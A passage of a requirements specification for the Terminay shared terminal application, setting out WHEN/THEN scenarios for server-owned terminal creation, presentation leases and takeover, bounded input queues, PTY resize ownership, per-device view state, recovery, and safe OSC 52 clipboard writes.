- **WHEN** the shared terminal panel runs in a Desktop host or a browser host
- **THEN** it uses the same panel client with no Electron or Node dependency

### Requirement: Terminal creation is a server-owned workspace mutation

The production shared Terminal route body SHALL be project-scoped from the current server-owned workspace snapshot. Creating a terminal SHALL be a server-owned workspace mutation: the server creates the PTY session and the corresponding terminal panel record, commits both under the next workspace revision, and publishes the ordered workspace event consumed by every connected client. The event SHALL accelerate reconciliation but SHALL NOT be an acknowledgement: after the create command returns, the initiating client SHALL actively read the authoritative delta and complete only when one atomic projection contains both the returned session and its terminal panel.

#### Scenario: Change notification lost

- **WHEN** the workspace change notification is lost during transport replacement
- **THEN** the initiating client still completes by actively reading the authoritative delta
- **AND** it completes only when one atomic projection contains both the returned session and its terminal panel

### Requirement: Renderer does not invent terminal panel identity

Renderer code SHALL NOT create durable terminal panel identity as a fallback for missing server state. It MAY only mount the xterm body for a server-owned panel, attach through `TerminayTerminalPanelClient`, and keep temporary local measurements that are either discarded or committed through explicit workspace commands.

#### Scenario: Server panel record missing

- **WHEN** a renderer lacks a server-owned terminal panel record
- **THEN** it does not create durable panel identity locally

### Requirement: Hydration presentation for an inactive tab

Because only the active terminal body is mounted, a newly created terminal SHALL NOT complete xterm hydration while its tab remains inactive. While hydration is in progress, the terminal tab SHALL use a small rotating loader in its icon position and the terminal body SHALL remain an undecorated empty terminal surface; it SHALL NOT show a centered Terminay mark or loading copy. The loader SHALL be removed when hydration completes, and an attachment failure SHALL replace the blank state with the actionable terminal error presentation.

#### Scenario: Newly created terminal hydrating

- **WHEN** a newly created terminal is hydrating
- **THEN** its tab shows a small rotating loader in the icon position and its body is an undecorated empty terminal surface
- **AND** no centered Terminay mark or loading copy is shown

#### Scenario: Attachment fails during hydration

- **WHEN** attachment fails while the terminal shows its blank hydration state
- **THEN** the actionable terminal error presentation replaces that blank state

### Requirement: Checkpoint restore then fit

A newly mounted terminal SHALL restore its checkpoint at the checkpoint's original grid, then fit to the active panel's non-zero viewport before hydration becomes visible and before it claims the current viewport dimensions from the PTY. A saved checkpoint grid SHALL NOT leave a newly activated terminal visibly narrow when its active panel is wider.

#### Scenario: Checkpoint narrower than the panel

- **WHEN** a saved checkpoint grid is narrower than the active panel's viewport
- **THEN** the terminal fits to the panel's non-zero viewport before hydration becomes visible
- **AND** it is not left visibly narrow

### Requirement: Server-side input write boundary

`TerminalInputSourceAdapter` SHALL be the server-side write boundary for keyboard, paste, macro, dictation, MCP, and remote sources. It SHALL validate the exact server, project, and session authorization, preserve per-session write ordering, track optional per-source sequence numbers, and bound bytes pending at that admission boundary before forwarding them to the PTY. Acceptance SHALL NOT mean that the shell has consumed or echoed the bytes.

#### Scenario: Concurrent input sources

- **WHEN** keyboard, macro, dictation, MCP, and remote input arrive for one session
- **THEN** per-session write ordering is preserved and bounded pending-byte admission is applied before bytes reach the PTY adapter

#### Scenario: Input reaching only its own PTY

- **WHEN** input or resize is submitted for a session
- **THEN** it reaches only that intended live PTY

### Requirement: Viewport dimension lease

Viewport changes SHALL use an explicit lease: one client claims `wide`, `narrow`, or `mobile` dimensions, the owner updates or releases them, and an expired or disconnected owner SHALL NOT continue to block another client from claiming the session.

#### Scenario: Owner disconnects

- **WHEN** the viewport-dimension owner disconnects or its lease expires
- **THEN** another client can claim the session's dimensions

### Requirement: Interactive presentation lease

Each live session SHALL have one interactive presentation lease shared by keyboard and paste input, viewport ownership, and emulator-generated protocol responses. Only its current holder MAY forward an xterm `onData` stream into the PTY. Other authorized clients SHALL remain live read-only observers and MAY request an explicit takeover; focus, attachment, or receipt of output alone SHALL NOT silently seize control. Handoff, disconnect, expiry, and revocation SHALL release the lease predictably and SHALL be visible to every attached client.

#### Scenario: Two clients attached to one session

- **WHEN** a Desktop client and a browser client are attached to one session
- **THEN** both render every output byte in order
- **AND** only the visible lease holder can produce interactive or emulator-generated input
- **AND** explicit takeover transfers that authority without duplicated terminal-query responses

#### Scenario: Observer focuses the terminal

- **WHEN** a read-only observer focuses, attaches, or receives output
- **THEN** it does not seize control without an explicit takeover

### Requirement: Lease expiry and renewal after suspension

Lease expiry SHALL distinguish an abandoned attachment from a temporarily suspended host. A still-live, write-authorized exact attachment MAY renew an unowned lease after its timers resume, including after operating-system sleep, and renewal SHALL NOT displace a different holder. If a presentation is read-only while no holder exists, its control surface SHALL remain visible and SHALL offer an explicit acquire action rather than silently discarding input behind an apparently interactive terminal.

#### Scenario: Host resumes from sleep

- **WHEN** a controlling attachment remains live across operating-system sleep and its timers resume
- **THEN** it renews the otherwise unowned lease
- **AND** renewal does not displace a different holder

#### Scenario: Automatic renewal cannot restore control

- **WHEN** automatic renewal cannot restore control and no holder exists
- **THEN** the terminal visibly offers acquisition
- **AND** it does not remain an unlabelled read-only surface silently discarding input

### Requirement: Initial presentation ownership

When a client creates a terminal, the server SHALL briefly reserve initial presentation ownership for that authenticated creator so reconciliation order cannot let an observing browser win a race by attaching first. The creator SHALL acquire the lease as part of its serialized attach; if it disconnects or fails to attach within the bounded reservation, the server SHALL elect an already attached write-authorized observer. For a pre-existing session with no reservation or holder, the first write-authorized attachment SHALL acquire the lease. Initial ownership SHALL NOT be a takeover and SHALL NOT displace an existing holder.

#### Scenario: Browser attaches before the creating desktop

- **WHEN** an observing browser attaches before the creating desktop client
- **THEN** the reservation keeps initial presentation ownership for the authenticated creator

#### Scenario: Creator never attaches

- **WHEN** the creator disconnects or fails to attach within the bounded reservation
- **THEN** the server elects an already attached write-authorized observer

#### Scenario: Pre-existing session

- **WHEN** a pre-existing session has no reservation and no holder
- **THEN** the first write-authorized attachment acquires the lease without displacing anyone

### Requirement: Control bar and takeover presentation

The owning surface SHALL show no controller badge or control affordance. A write-authorized observer SHALL show takeover UI only while it does not hold the presentation lease, as a full-width terminal bar with one quiet "Take control" action whose accessible name is "Take control of this terminal". While a different live attachment is the holder the bar SHALL read "Another device has control."; while the lease is released or expired and no attachment holds it, the bar SHALL read "No device has control.". The action SHALL request the same explicit acquire or takeover as before. A lease conflict SHALL be normal read-only presentation state, not a connection failure. The control bar SHALL be an opaque themed layout row above the terminal viewport that reserves its own height and never covers terminal output, the cursor, or the emulator input surface. Its geometry and appearance SHALL come from the one shared renderer component and stylesheet in desktop and browser clients, and SHALL remain stable across active-tab changes.

#### Scenario: Sole attachment

- **WHEN** a sole local or remote attachment owns a terminal
- **THEN** it silently owns and fills that terminal with no controller or read-only badge

#### Scenario: Another device holds the lease

- **WHEN** a different live attachment holds the presentation lease
- **THEN** the write-authorized observer sees a full-width bar reading "Another device has control." with a "Take control" action
- **AND** the state is presented as normal read-only presentation, not a connection failure

#### Scenario: No device holds the lease

- **WHEN** the presentation lease is released or expired and no attachment holds it
- **THEN** the write-authorized observer sees the bar reading "No device has control." with a "Take control" action

### Requirement: Takeover survives congestion recovery

Congestion recovery SHALL NOT drop the takeover action or apply it to a detached attachment: if the observer clicks during checkpoint resync, the replacement attach SHALL perform the requested acquire or takeover. Presentation events with an older revision SHALL NOT overwrite a newer local presentation state.

#### Scenario: Takeover clicked during resync

- **WHEN** an observer requests takeover while a checkpoint resync is in progress
- **THEN** the replacement attach performs the requested acquire or takeover

#### Scenario: Stale presentation event

- **WHEN** a presentation event arrives with an older revision than local state
- **THEN** it does not overwrite the newer local presentation state

### Requirement: Terminal journal routing

Terminal journal consumers SHALL route by the exact server, project, session, client, and attachment identity before strict event decoding. Auxiliary or other-client journal payloads SHALL NOT detach a valid terminal stream. An unknown event that does claim the exact attachment SHALL fail closed as a protocol violation.

#### Scenario: Payload for another client

- **WHEN** an auxiliary or other-client journal payload arrives
- **THEN** it does not detach the valid terminal stream

#### Scenario: Unknown event claiming the exact attachment

- **WHEN** an unrecognized event claims the exact server, project, session, client, and attachment identity
- **THEN** it fails closed as a protocol violation

### Requirement: Rejected input after a control change

If control changes while emulator or keyboard bytes are already queued, a server `presentation_owner` rejection SHALL definitively mean those bytes were not delivered. The old controller SHALL discard that stale queue and remain attached as a read-only observer, and SHALL NOT show a connection error or retry action.

#### Scenario: Control changes with queued bytes

- **WHEN** a server `presentation_owner` rejection is returned for queued emulator or keyboard bytes
- **THEN** those bytes were not delivered, the old controller discards the stale queue, and it remains attached as a read-only observer
- **AND** no connection error or retry action is shown

### Requirement: Presentation command result envelope

Presentation acquire, takeover, and renewal SHALL expose the presentation state as the standard command result payload. Because presentation state contains its own `revision`, the server handler SHALL retain the internal command-result wrapper so the dispatcher does not reinterpret that domain revision as transport metadata. The wire response SHALL contain exactly one command result envelope.

#### Scenario: Acquire returns presentation state

- **WHEN** an acquire, takeover, or renewal command returns presentation state carrying its own `revision`
- **THEN** the domain revision is not reinterpreted as transport metadata
- **AND** the wire response contains exactly one command result envelope

### Requirement: Ownership fits and publishes the viewport

Initial ownership and explicit takeover SHALL immediately fit the terminal to the owning surface and submit its current viewport. A resize attempted before the asynchronous attach completed SHALL be retained and submitted once ownership is known, so an unshared terminal always fills its panel and never retains a stale observer viewport.

#### Scenario: Resize before attach completes

- **WHEN** a resize is attempted before the asynchronous attach has completed
- **THEN** it is retained and submitted once ownership is known
- **AND** the terminal fills its panel rather than retaining a stale observer viewport

### Requirement: Coalesced resize submission

The controlling renderer SHALL fit its local emulator on every layout observation but SHALL coalesce a burst of changed viewport dimensions before submitting the authoritative PTY resize. The initial ownership and explicit-takeover viewport SHALL remain immediate. An interactive window or panel drag SHALL publish its final settled dimensions once.

#### Scenario: Interactive drag

- **WHEN** the user drags a window or panel edge through many intermediate sizes
- **THEN** the local display keeps fitting responsively and the authoritative PTY resize is published once with the final settled dimensions

### Requirement: Canonical PTY grid owned by the holder

The current presentation holder SHALL exclusively define the canonical PTY columns and rows. Every accepted holder resize SHALL be published to each exact terminal attachment. Read-only observers SHALL adopt that canonical grid locally, scaling it to their available panel when necessary, and their own layout observers SHALL NOT submit a resize or alter PTY dimensions. Attach and resume SHALL deliver the current canonical dimensions before replayed output. On takeover, the former holder's resize lease SHALL be released, the new holder SHALL clear any observer-size override, fit its own viewport, and immediately publish its dimensions; taking control back SHALL perform the same transition in reverse.

#### Scenario: Observer resizes its panel

- **WHEN** a read-only observer's panel changes size
- **THEN** it scales the canonical grid locally
- **AND** it submits no resize and does not alter PTY dimensions

#### Scenario: Attach delivers dimensions

- **WHEN** a client attaches or resumes
- **THEN** it receives the current canonical dimensions before replayed output

#### Scenario: Takeover

- **WHEN** an observer takes over the presentation
- **THEN** the former holder's resize lease is released, the new holder clears any observer-size override, fits its own viewport, and immediately publishes its dimensions

### Requirement: Non-interactive sources do not own presentation

Server-authorized non-interactive sources such as macros, dictation, and MCP SHALL retain their own scoped command authorization and SHALL enter the same ordered input queue, but SHALL NOT acquire presentation ownership. Automatic terminal replies SHALL NOT be identified by filtering particular escape strings; the complete emulator input stream SHALL be gated so two renderers cannot answer one PTY query and inject duplicate control responses.

For live PTY output, the terminal SHALL answer supported standard queries, including device attributes, device status and cursor position, and terminal colors. A controlling attachment that receives the live output owns its replies. When no controlling attachment receives the output and the server has valid emulation state, the owning server SHALL answer from that state. Presenting the same bytes from a checkpoint or retained output SHALL NOT cause a second reply. Server-generated replies SHALL go only to the originating live PTY and SHALL NOT count as user input or recording input. Clipboard queries remain unanswered. The OSC 7501 program-status capability continues to use its own server reply path.

#### Scenario: Macro sends input

- **WHEN** a macro, dictation, or MCP source sends input
- **THEN** it enters the same ordered input queue under its own scoped authorization
- **AND** it does not acquire presentation ownership

#### Scenario: PTY queries the emulator

- **WHEN** the PTY issues a query that the emulator answers automatically
- **THEN** gating the complete emulator input stream prevents a second renderer from injecting a duplicate control response

#### Scenario: A background program asks before any tab attaches

- **WHEN** a program writes a cursor position query to a running PTY before a controlling tab attaches
- **THEN** the program receives one report for the current cursor position without waiting for an attach

#### Scenario: A controller receives a live query

- **WHEN** a controlling tab receives the live output containing a query
- **THEN** that controller can answer it once, and the server and observers send no reply

#### Scenario: A display renders previously processed output

- **WHEN** an attachment renders retained output, or takes control after receiving output as an observer
- **THEN** it sends no reply for a query the server or another controller owned

### Requirement: Terminal identity survives moves and window adoption

Terminal identity SHALL survive panel moves and native-window adoption.

#### Scenario: Panel moved or window adopted

- **WHEN** a terminal panel is moved or its native window is adopted
- **THEN** the terminal's identity is unchanged

### Requirement: Renderer reload restores interactive control

Reloading a renderer, including a cache-ignoring Force reload, SHALL hydrate each still-running session from its checkpoint and SHALL make the restored surface the interactive presentation owner. Input and live output SHALL resume immediately, and a stale attachment from the discarded document SHALL NOT leave the tab looking live while silently discarding keystrokes.

#### Scenario: Force Reload

- **WHEN** a renderer is reloaded, including a cache-ignoring Force reload
- **THEN** each still-running session hydrates from its checkpoint and the restored surface becomes the interactive presentation owner
- **AND** input and live output resume immediately without a stale attachment silently discarding keystrokes

### Requirement: Workspace facts sync to every device

A workspace's contents SHALL be shared across devices. Workspace facts SHALL sync to every device: a terminal existing, its title, its project, its shell, its output, and its removal. Closing a terminal SHALL remove it everywhere.

#### Scenario: Terminal closed on one device

- **WHEN** a user closes a terminal on one device
- **THEN** it is removed on every device, because the terminal is gone

#### Scenario: Terminal created on one device

- **WHEN** a terminal is created on one device
- **THEN** it appears on every device with its title, project, shell, and output

### Requirement: View state stays local to each device

View state SHALL NOT sync: which terminal tab is selected, which project tab is selected, split layout and pane sizes, scroll position, and focus. A terminal created on one device SHALL be selected only on the device that created it. A device reading one terminal SHALL NOT be moved to another because a second device made or selected something. An MCP agent acting for a device SHALL change only that device's view, through the MCP workspace view, and SHALL NOT change any other device's view.

#### Scenario: Second device creates a terminal

- **WHEN** a second device creates or selects a terminal
- **THEN** the first device's selection, layout, pane sizes, scroll position, and focus are unchanged

#### Scenario: Agent arranges one device's tabs

- **WHEN** an agent the first device is talking to arranges tabs into a grid
- **THEN** the first device shows the grid and a second device showing the same folder keeps its own layout

### Requirement: Per-device selection memory

Each device SHALL remember its own selection per project and restore it on reconnect, and SHALL remember whether the Home dashboard rather than a project was the selected view. That memory SHALL be treated as a hint: a remembered selection SHALL be validated against what exists and otherwise discarded, and a remembered Home selection that cannot be restored SHALL fall back to a project. Storage that is unavailable, full, or disabled SHALL mean the device starts fresh rather than failing. A device with nothing selected SHALL take the first terminal it adopts. When the selected terminal is closed anywhere, each device SHALL independently select a neighbour.

#### Scenario: Workspace changed while away

- **WHEN** a device reconnects to a workspace whose projects and terminals have changed
- **THEN** its remembered selection is validated against what exists and otherwise discarded

#### Scenario: Home remembered

- **WHEN** a device that had the Home dashboard selected reconnects
- **THEN** the Home dashboard is selected again

#### Scenario: Storage unavailable

- **WHEN** device storage is unavailable, full, or disabled
- **THEN** the device starts fresh rather than failing

#### Scenario: Nothing selected

- **WHEN** a device has nothing selected
- **THEN** it takes the first terminal it adopts rather than showing a blank workspace or following another device

#### Scenario: Selected terminal closed

- **WHEN** the selected terminal is closed anywhere
- **THEN** each device independently selects a neighbour

### Requirement: Congestion is not a connection failure

High-volume delivery, slow-renderer isolation, attachment-scoped resync, and recovery after genuine transport loss SHALL follow the terminal stream congestion and recovery contract. Terminal presentation congestion SHALL NOT invalidate the shared workspace connection.

#### Scenario: Terminal floods output

- **WHEN** a terminal's presentation becomes congested
- **THEN** the shared workspace connection remains valid

### Requirement: Current-directory and foreground-process observation

Current-directory and foreground-process observation SHALL inspect the session's own PTY process on the server that owns it.

#### Scenario: Observing a session

- **WHEN** a terminal session's current directory or foreground process is observed
- **THEN** the server inspects that session's own PTY process

### Requirement: Abandoned host queries

A foreground, working-directory, process-table or host-statistics query that its caller replaces, gives up on at a deadline, or disposes SHALL release its caller at once, with the reason it was abandoned, and SHALL ask the host process answering it to stop. A query abandoned before it starts SHALL start no host process. Abandoning a query SHALL NOT end or disturb the process that hosts the terminal service, whatever part of the query's output has arrived, including when an attached debugger makes the request while that output is being delivered. Output that arrives after a query is abandoned SHALL be discarded.

#### Scenario: Replaced while its output is being delivered

- **WHEN** a fresh foreground observation replaces one whose process-table output is being delivered at that moment
- **THEN** the hosting process keeps running and the fresh observation settles

#### Scenario: Given up on before the host answers

- **WHEN** a caller gives up on a query at its deadline while its host process has not answered
- **THEN** the caller is released with that reason without waiting for the process, and the process is asked to stop

#### Scenario: Output after a query is abandoned

- **WHEN** a host process writes output after its query was abandoned
- **THEN** the output is discarded and the caller's outcome does not change

#### Scenario: Abandoned before it starts

- **WHEN** a query is requested with a request that has already been abandoned
- **THEN** no host process starts

### Requirement: Terminal authorization identity

The server terminal boundary SHALL use immutable `{serverId, projectId, sessionId}` identity. Input SHALL be accepted only for that exact live session and SHALL be bounded by the negotiated input-byte limit; resize and termination SHALL use the same authorization boundary.

A terminal SHALL change project only when the server commits a `panel.move` of its panel. That commit SHALL retire the terminal's identity under the source project and bind an identity under the target project for the same PTY, with the same session id, scrollback, and output position. An identity SHALL never be edited in place: every attachment, presentation lease, checkpoint pin, queued input, resize ownership, and capability bound to the retired identity SHALL end with it, and a request that names the retired identity SHALL be rejected. The terminal SHALL be listed, observed for close protection, and reported in activity and agent status under the target project only.

#### Scenario: Input for another session

- **WHEN** input, resize, or termination is addressed to a session other than the exact live authorized one
- **THEN** it is rejected

#### Scenario: Terminal moved to another project

- **WHEN** the server commits a move of a live terminal's panel to another project
- **THEN** the same PTY continues under an identity in the target project, with its session id, scrollback, and output position unchanged

#### Scenario: Request under the retired identity

- **WHEN** input, resize, attach, or termination names a moved terminal's source project
- **THEN** it is rejected, and nothing bound to the retired identity remains usable

#### Scenario: Client attached during a move

- **WHEN** a client is attached to a terminal as its panel is moved to another project
- **THEN** that attachment ends, and the client attaches under the target project identity and continues from the terminal's retained output

#### Scenario: Project listings after a move

- **WHEN** terminals are listed or observed for the source project and for the target project after a move
- **THEN** the moved terminal appears under the target project and not under the source project

### Requirement: Server-owned terminal note

A terminal's note SHALL be part of the server-owned terminal panel. Adding, editing, or removing a note SHALL be a canonical server mutation, bounded in length by the server, and SHALL reach every authorized connected client. A client SHALL present the note from server workspace state. Editing a note SHALL advance the terminal's metadata revision.

#### Scenario: Note shared between clients

- **WHEN** a user edits a terminal's note on one client
- **THEN** every other authorized client presenting that terminal shows the same note

#### Scenario: Note survives a fresh client

- **WHEN** a client reloads or reconnects after a note was edited
- **THEN** it shows the note from server state

#### Scenario: Oversized note rejected

- **WHEN** a client submits a note longer than the server's note limit
- **THEN** the server rejects the mutation and the existing note is unchanged

### Requirement: Touch text selection by hold

A touch held stationary over the xterm surface for one second SHALL enter text selection for the remainder of that gesture: the word under the touch SHALL be selected, subsequent movement SHALL extend the selection, and xterm's panning SHALL be suppressed until the touch is released. A touch that travels beyond the movement threshold before the hold elapses SHALL remain a pan and SHALL NOT be translated or suppressed. A gesture that entered text selection SHALL NOT focus the terminal on release and SHALL NOT cause a software keyboard to be presented. A selection made this way SHALL offer a copy affordance, since a touch device cannot reach the terminal context menu.

Hold-to-select SHALL be governed by an **Edit > Enable text selection** toggle that is enabled by default and remembered per device. The preference SHALL NOT travel between devices or reach host settings. While it is disabled, a hold SHALL behave exactly as a touch that never held.

#### Scenario: Holding to select

- **WHEN** a user touches the xterm surface and holds it stationary for one second
- **THEN** the word under the touch is selected
- **AND** movement that follows extends the selection instead of panning the terminal

#### Scenario: Releasing a touch selection

- **WHEN** the user lifts the finger that made a touch selection
- **THEN** the selection remains and a copy affordance is offered for it
- **AND** the terminal is not focused and no software keyboard is presented

#### Scenario: A pan is never a selection

- **WHEN** a touch travels beyond the movement threshold before the hold elapses
- **THEN** no selection is made and xterm handles the gesture as it handles any other touch pan

#### Scenario: Holding in a mouse tracking program

- **WHEN** a user holds stationary for one second while the foreground program is in mouse tracking mode
- **THEN** the hold selects text for the length of that gesture
- **AND** the program's own drag handling is restored when the touch is released

#### Scenario: Text selection disabled

- **WHEN** Enable text selection is off and a user holds stationary over the terminal
- **THEN** no selection is made and the touch behaves exactly as it would without the feature

#### Scenario: The preference is per device

- **WHEN** a device changes Enable text selection
- **THEN** the choice is remembered for that device only and no other device attached to the workspace is affected

### Requirement: A terminal's tab shows the live title fact

A terminal's tab, its sidebar row, and every list that names the terminal SHALL show the displayed title the server publishes for it as a live terminal title fact. When that title changes, only the elements that show that terminal's title SHALL be rendered again. Until a title fact has arrived for a terminal, its tab SHALL show the title held in workspace state.

#### Scenario: Title changes on one of several terminals

- **WHEN** one terminal's displayed title changes while several terminals are open
- **THEN** that terminal's tab and the rows that name it show the new title, and no other terminal's tab or panel is rendered again

#### Scenario: Typing while another terminal's title animates

- **WHEN** a person types in one terminal while a program in another rewrites its title once a second
- **THEN** the terminal being typed in is not rendered again by the title changes

#### Scenario: Server that publishes no title facts

- **WHEN** a client is connected to a server that publishes no live title facts
- **THEN** each terminal's tab shows the title held in workspace state

### Requirement: Terminal panel parameters change only when their values do

A client SHALL hand a terminal panel a new presentation parameter only when its value differs from the one the panel holds. Reconciling panels against a workspace projection in which a terminal is unchanged SHALL leave that terminal's panel and tab unrendered.

#### Scenario: Reconciliation with nothing changed for a terminal

- **WHEN** panels are reconciled against a projection in which a terminal's title, note, emoji, colour, and activity setting are unchanged
- **THEN** that terminal's panel and tab are not rendered again

### Requirement: Input survives an attachment handoff

A mounted terminal panel SHALL hold ordered input through its own attachment replacement until a hydrated replacement controls presentation. A definitively refused write SHALL be sent once; confirmed writes SHALL NOT be repeated. An uncertain write and its queued successors SHALL NOT be sent again, and the interruption SHALL be visible. Read-only replacements SHALL discard held input and refuse further input.

#### Scenario: Typing through congestion recovery

- **WHEN** a terminal's stream is ended as congested while keys are queued behind a write in flight and the user keeps typing during recovery and the in-flight write confirms delivery
- **THEN** after the replacement attachment hydrates, the PTY receives every key once, in the order typed

#### Scenario: Typing before the first presentation is known

- **WHEN** a user types into a terminal whose first attach has not yet reported its presentation
- **THEN** the keys are held and delivered once the attachment holds the presentation lease

#### Scenario: A write refused on the replaced attachment

- **WHEN** a write sent on an attachment that has since been replaced is refused before it reached the PTY
- **THEN** the replacement attachment sends it once, ahead of any later input

#### Scenario: A write whose outcome is unknown

- **WHEN** a write sent on an attachment that has since been replaced fails with an unknown outcome
- **THEN** it is not sent again, queued successors are discarded, an input interruption notice is shown, and new input is accepted only after the replacement hydrates and controls presentation

#### Scenario: The replacement is a read-only observer

- **WHEN** the replacement attachment reports a read-only presentation
- **THEN** the held input is discarded, further input is refused, and the terminal shows its read-only presentation

### Requirement: Bounded and visible pending input

Pending keyboard and clipboard input SHALL have aggregate bounds. Overflow SHALL be visible and SHALL pause input until acknowledged with control available. Unsent successors SHALL be discarded rather than silently truncating a command. No terminal write SHALL exceed one bounded chunk, sized so its encoded `terminal.input` command fits the default protocol header limit. Large pastes, and any single admitted text input larger than one bounded chunk, SHALL deliver Unicode-safe ordered chunks ahead of later input and release retained capacity on completion, cancellation, or discard.

#### Scenario: Keyboard queue fills

- **WHEN** delayed delivery exhausts the terminal's pending keyboard-input bound
- **THEN** the terminal reports the refusal visibly, discards pending unsent input, and requires acknowledgement of the interruption before more input

#### Scenario: Paste capacity fills

- **WHEN** a paste exceeds the aggregate retained clipboard capacity
- **THEN** it is refused visibly rather than retained without a bound or silently truncated

#### Scenario: One oversized text input

- **WHEN** one text input larger than a bounded chunk is admitted for a terminal outside the paste path
- **THEN** it reaches the PTY in ordered, Unicode-safe bounded chunks, before input admitted after it
- **AND** the terminal stays attached, and a paste's Stop control does not cancel it

#### Scenario: One oversized binary input

- **WHEN** one binary input larger than a bounded chunk is admitted
- **THEN** it reaches the PTY in ordered bounded chunks if it fits the pending keyboard-input bound
- **AND** otherwise it is refused visibly as a whole, with no part of it sent

#### Scenario: Competing production sources

- **WHEN** interactive input, a macro, dictation, an automation, or an app-window message is admitted for one terminal
- **THEN** all sources use the same bounded per-session queue with their existing authorization

### Requirement: Input interruption notices reflect readiness

An input interruption notice SHALL remain visible while a replacement attachment is pending, with continuation disabled until hydration and control permit it. A read-only observer SHALL hide the notice without clearing the interruption state or enabling input; regaining control SHALL restore the notice. Closing the queue SHALL clear its displayed notice.

#### Scenario: Notice during replacement

- **WHEN** an uncertain-outcome or overflow notice is visible before the replacement holds control
- **THEN** a pending replacement keeps the notice visible with continuation disabled, a read-only replacement hides it, and regaining control restores it before explicit continuation

#### Scenario: Queue closes with an interruption notice

- **WHEN** a terminal input queue closes while an interruption notice is displayed
- **THEN** its notice clears rather than retaining an enabled action against a closed queue

### Requirement: Held terminal presentation survives recovery

A running terminal retained by a presentation-capable holder SHALL recover its screen, active buffer, cursor, mouse tracking and encoding, bracketed paste, and focus reporting before a fresh client becomes interactive. Recovery SHALL preserve terminal identity, the running process, canonical geometry, and real PTY byte positions independently of the bounded raw-output window.

#### Scenario: Startup setup is older than retained history

- **WHEN** an interactive terminal's setup bytes have left the holder's raw replay window and its server restarts
- **THEN** the same running process receives clicks, wheel events, and keyboard input through its recovered presentation
- **AND** wheel gestures do not scroll terminal history while the program has mouse tracking enabled

#### Scenario: Modes change while no server is attached

- **WHEN** a held program changes input modes or switches screen buffers while its server is disconnected
- **THEN** recovery restores its latest parser-safe state and ordered output tail
- **AND** the state reflects changes made while disconnected rather than the last state observed by the server

#### Scenario: Fragmented control sequence crosses recovery

- **WHEN** the holder's latest output ends inside a control sequence or UTF-8 character
- **THEN** recovery restores a preceding parser-safe checkpoint and the exact ordered tail before subsequent live bytes
- **AND** no partial sequence is interpreted as ordinary screen text or lost

#### Scenario: Mouse capture is disabled before recovery

- **WHEN** a program has disabled mouse capture before its held terminal is recovered
- **THEN** selection and ordinary terminal scrolling remain available
- **AND** recovery does not force mouse capture or infer modes from the program's name

#### Scenario: Presentation limits are exceeded

- **WHEN** bounded presentation recovery is unavailable or invalid
- **THEN** recovery reports a presentation failure without ending or replacing the running process
- **AND** it does not silently substitute default terminal modes for unavailable state

#### Scenario: Restoration stays outside PTY output

- **WHEN** the server installs recovered presentation before admitting subsequent live output
- **THEN** restoration bytes do not become PTY output, input, recordings, or activity
- **AND** later raw output and resize transitions take effect once in their original order

### Requirement: A running terminal always has a panel

Terminay Server SHALL keep every running terminal shown by a terminal panel in its project. A running terminal that has had no panel for 5 seconds SHALL be given a new terminal panel in its project's General folder, wherever General sits in the folder order, titled with that project's next default terminal title. A terminal that gets a panel, exits, or is ended within those 5 seconds SHALL NOT be given another. A running terminal whose project no longer exists SHALL be ended. The server SHALL check after every committed workspace change and once when it starts, and SHALL NOT poll to do so.

#### Scenario: A closed tab whose shell keeps running

- **WHEN** a user closes a terminal tab and its shell is still running 5 seconds later
- **THEN** the terminal appears again as a tab in its project's General folder
- **AND** closing the project warns only about terminals that are shown

#### Scenario: A closed tab whose shell is ended

- **WHEN** a user closes a terminal tab and the server ends its shell
- **THEN** the terminal is no longer running
- **AND** it does not appear again as a tab

#### Scenario: A terminal started without a panel

- **WHEN** a terminal is running in a project and no panel shows it for 5 seconds
- **THEN** it is given a panel in that project's General folder, titled with the project's next default terminal title, even when General is not the first folder

#### Scenario: A terminal whose creator places it

- **WHEN** a terminal's creator commits its panel within 5 seconds of starting it
- **THEN** the terminal has exactly that one panel

#### Scenario: A terminal that ends while panel-less

- **WHEN** a terminal without a panel exits within 5 seconds
- **THEN** no panel is created for it

#### Scenario: A terminal whose project is gone

- **WHEN** a terminal is still running after its project was closed
- **THEN** the server ends it and creates no panel for it

### Requirement: Terminals off screen do not resize their PTY

A mounted terminal whose project or folder workspace is not the one on screen SHALL NOT fit its emulator to its panel or submit a PTY resize, whatever happens to the window's size meanwhile. When that workspace comes on screen, the terminal SHALL fit to its panel and, if it controls the session and its grid differs from the PTY's, submit one resize with the settled dimensions. A pending forced fit, such as one from initial ownership or takeover, SHALL be kept and performed when the terminal comes on screen.

#### Scenario: Window resized while a project is in the background

- **WHEN** the window changes size while a terminal's project is in the background
- **THEN** that terminal's PTY receives no resize

#### Scenario: Background project brought forward

- **WHEN** the user brings forward a project whose terminal's panel size changed while it was in the background
- **THEN** the terminal fits its panel and submits one resize for its new grid

### Requirement: Program clipboard writes through OSC 52

A terminal SHALL honour an OSC 52 clipboard write in live program output by writing its decoded text to the clipboard of the device showing the terminal: through the presentation bridge on Desktop, and through the Clipboard API in a browser. Every OSC 52 target SHALL write the one system clipboard. The sequence SHALL never be drawn as text.

#### Scenario: A program on a remote server copies

- **WHEN** a program on a remote server writes `ESC ] 52 ; c ; <base64 of "hello"> BEL` while a Desktop window shows its terminal
- **THEN** the Desktop's clipboard holds `hello`

#### Scenario: Multi-line text

- **WHEN** a program copies text containing tabs and line breaks
- **THEN** the clipboard holds that text unchanged

#### Scenario: The browser refuses

- **WHEN** a browser refuses the clipboard write
- **THEN** the terminal keeps rendering output and accepting input

### Requirement: Program clipboard writes are write-only, live-only and bounded

A terminal SHALL never answer an OSC 52 query and SHALL never write anything to the PTY because of an OSC 52 sequence. Output replayed on attach, on reconnect, from a checkpoint or from a recording SHALL never write the clipboard. A request SHALL be ignored when its payload is empty, is not valid base64, is not UTF-8 text, decodes to more than 1 MiB, or contains a control character other than tab, line feed and carriage return.

#### Scenario: A program asks to read the clipboard

- **WHEN** a program writes `ESC ] 52 ; c ; ? BEL`
- **THEN** nothing is written to the PTY and the clipboard is unchanged

#### Scenario: Reattaching to a terminal that copied earlier

- **WHEN** a client attaches or reconnects to a terminal whose history contains an OSC 52 write
- **THEN** the clipboard is not written

#### Scenario: Text with an escape sequence

- **WHEN** a program writes an OSC 52 request whose decoded text contains an ESC character
- **THEN** the clipboard is unchanged

#### Scenario: An empty request

- **WHEN** a program writes `ESC ] 52 ; c ; BEL`
- **THEN** the clipboard is unchanged

### Requirement: The chrome around a terminal uses shared parts
